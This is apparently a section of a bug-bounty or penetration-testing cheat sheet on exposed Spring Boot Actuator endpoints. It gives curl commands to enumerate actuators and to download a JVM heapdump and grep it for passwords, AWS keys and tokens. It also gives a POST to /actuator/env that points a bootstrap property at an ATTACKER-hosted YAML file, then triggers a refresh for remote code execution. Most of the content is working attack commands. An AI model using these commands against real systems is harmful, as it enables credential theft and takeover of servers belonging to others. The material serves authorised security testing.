### Spring Boot Actuator (`/actuator/env`, `/heapdump`, `/gateway`)

**Fingerprint:** `X-Application-Context` header, Whitelabel Error Page, `/actuator` returns a JSON link index.

```bash
# Detection — enumerate exposed actuators (try both old and new base paths)
for p in env health info heapdump mappings configprops gateway threaddump beans; do
  for base in /actuator /; do
    curl -s -o /dev/null -w "%{http_code} ${base}${p}\n" "https://target.com${base}${p}"
  done
done
# 200 on /actuator/env or /actuator/heapdump = lead
```

**Exploit — heapdump secret extraction (Critical, no auth needed):**
```bash
# Download the JVM heap snapshot, then grep live secrets out of it
curl -s "https://target.com/actuator/heapdump" -o heap.hprof   # often 50-500MB
strings heap.hprof | grep -iE 'password|secret|aws_|api[_-]?key|jdbc:|authorization|bearer ' | sort -u
# Heap routinely contains: DB creds, AWS access/secret keys, internal service URLs,
# Basic-Auth blobs, session tokens. Each extracted live credential = its own finding.
```

**Exploit — `/env` write -> RCE (Critical, when POST is allowed on older Boot 1.x/2.x):**
```bash
# 1. Point a property at an attacker-controlled XML/YAML to trigger remote bean load
curl -s "https://target.com/actuator/env" -X POST -H "Content-Type: application/json" \
  -d '{"name":"spring.cloud.bootstrap.location","value":"http://ATTACKER/x.yml"}'
# 2. /actuator/refresh re-reads it -> deserialization / SpEL -> RCE (eureka-client gadget classic)
curl -s "https://target.com/actuator/refresh" -X POST
```

> **Submittable:** an extracted live credential, or proven RCE. **N/A:** `/actuator/health` exposed alone, or `/env` with all values masked as `******`.

---

